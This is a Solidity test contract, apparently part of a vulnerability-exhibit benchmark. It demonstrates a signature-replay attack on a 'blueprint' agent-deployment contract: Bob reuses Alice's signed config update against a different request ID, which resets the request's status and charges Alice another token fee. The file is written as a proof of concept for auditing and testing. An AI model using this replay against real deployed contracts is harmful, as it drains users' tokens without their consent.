// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L02_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant COST = 100e18;

    address private alice;
    address private bob = address(0xB0B);
    address private worker;

    bytes32 private project1 = bytes32(uint256(1));
    bytes32 private project2 = bytes32(uint256(2));
    bytes32 private req1;
    bytes32 private req2;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        worker = workerAddress;

        _setupPayments();
        _createAgents();

        bytes memory sig = _signUpdate(project1, "updatedConfig1");

        // Alice legitimately uses her signature on req1.
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), project1, req1, "updatedConfig1", sig
        );

        // Snapshot victim after the legitimate update.
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Worker submits proof for req2, making it GeneratedProof.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(project2, req2, "proof2");
        assertEq(_status(req2), 5, "req2 not GeneratedProof");

        // Bob replays Alice's signature against a different requestID.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), project1, req2, "updatedConfig1", sig
        );

        assertEq(_status(req2), 2, "req2 status not reset to Pickup");
        assertEq(mockToken.balanceOf(alice), beforeBal - COST, "victim not charged");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAgents() private {
        vm.startPrank(alice);
        req1 = blueprint.createAgentWithToken(
            project1, "base64Proposal1", worker, "serverURL", address(mockToken)
        );
        req2 = blueprint.createAgentWithToken(
            project2, "base64Proposal2", worker, "serverURL", address(mockToken)
        );
        vm.stopPrank();
    }

    function _signUpdate(bytes32 projectId, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, config, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _status(bytes32 requestID) private view returns (uint8 s) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (s, ) = abi.decode(data, (uint8, address));
    }
}
